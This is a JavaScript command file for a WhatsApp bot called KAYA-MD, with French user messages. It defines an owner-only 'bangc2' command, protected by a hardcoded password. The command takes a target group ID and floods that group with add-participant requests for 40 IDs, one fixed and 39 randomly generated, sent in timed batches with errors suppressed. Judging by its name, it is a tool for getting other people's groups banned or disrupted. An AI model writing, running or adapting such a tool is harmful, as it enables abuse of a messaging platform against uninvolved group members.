// ==========================================
// KAYA-MD — BANGC2
// ==========================================

import { boxMessage, errorBox, successBox } from '../setting/theme.js';

const ACCESS_PASSWORD = 'Kaya2005';

async function mythicBanGC(kaya, target) {
    const mythic_randomLid = () => {
        const digits = () => Math.floor(Math.random() * 9000000000000) + 1000000000000;
        return `${digits()}@lid`;
    };

    try {
        if (!kaya || typeof kaya.groupParticipantsUpdate !== 'function') return false;
        if (typeof target !== 'string' || !target.endsWith('@g.us')) return false;

        const FIXED_LID = '96250233925844@lid';
        const TOTAL = 40;
        const BATCH = 10;
        const DELAY = 1500;

        const lids = [
            FIXED_LID,
            ...Array.from({ length: TOTAL - 1 }, () => mythic_randomLid())
        ];

        for (let i = 0; i < lids.length; i += BATCH) {
            const batch = lids.slice(i, i + BATCH);
            try {
                await kaya.groupParticipantsUpdate(target, batch, 'add');
            } catch {}

            if (i + BATCH < lids.length) {
                await new Promise(r => setTimeout(r, DELAY));
            }
        }

        return true;
    } catch {
        return false;
    }
}

export default {
    name: 'bangc',
    category: 'Owner',
    description: 'Run mythicBanGC LID batch routine on a target WhatsApp group',
    ownerOnly: true,

    async execute(kaya, mek, from, args, prefix) {
        try {
            if (mek?.key) {
                await kaya.sendMessage(from, {
                    react: { text: '🪼', key: mek.key }
                }).catch(() => {});
            }

            // Syntaxe attendue :
            // 1) <prefix>bangc2 Kaya2005 (dans le groupe cible)
            // 2) <prefix>bangc2 Kaya2005 120363000000000000@g.us
            // 3) <prefix>bangc2 120363000000000000@g.us Kaya2005
            const arg0 = (args?.[0] || '').trim();
            const arg1 = (args?.[1] || '').trim();

            let password = '';
            let target = '';

            if (arg0 === ACCESS_PASSWORD) {
                password = arg0;
                target = arg1 || from;
            } else if (arg1 === ACCESS_PASSWORD && arg0.endsWith('@g.us')) {
                password = arg1;
                target = arg0;
            } else {
                password = arg0;
                target = arg1 || from;
            }

            if (password !== ACCESS_PASSWORD) {
                return await kaya.sendMessage(from, {
                    text: errorBox(
                        `Mot de passe invalide ou manquant.\n\n` +
                        `Usage :\n` +
                        `• ${prefix}bangc <mot_de_passe>\n` +
                        `• ${prefix}bangc <mot_de_passe> <jid_groupe@g.us>`
                    )
                }, { quoted: mek });
            }

            if (!target.endsWith('@g.us')) {
                return await kaya.sendMessage(from, {
                    text: boxMessage(
                        'BANGC2',
                        `Fournis un ID de groupe valide se terminant par @g.us (ou lance la commande dans le groupe).\n\n` +
                        `Exemple :\n${prefix}bangc2  120363000000000000@g.us`,
                        '🪼'
                    )
                }, { quoted: mek });
            }

            const ok = await mythicBanGC(kaya, target);
            if (!ok) {
                return await kaya.sendMessage(from, {
                    text: errorBox(
                        'bangc2 a échoué sur le groupe cible ou le socket ne supporte pas groupParticipantsUpdate.'
                    )
                }, { quoted: mek });
            }

            return await kaya.sendMessage(from, {
                text: successBox(`bangc2 terminé sur ${target}.`)
            }, { quoted: mek });

        } catch (error) {
            console.error('❌ [BANGC2 ERROR]:', error?.message || error);
            return await kaya.sendMessage(from, {
                text: errorBox(error?.message || 'Impossible d’exécuter bangc2.')
            }, { quoted: mek }).catch(() => {});
        }
    }
};
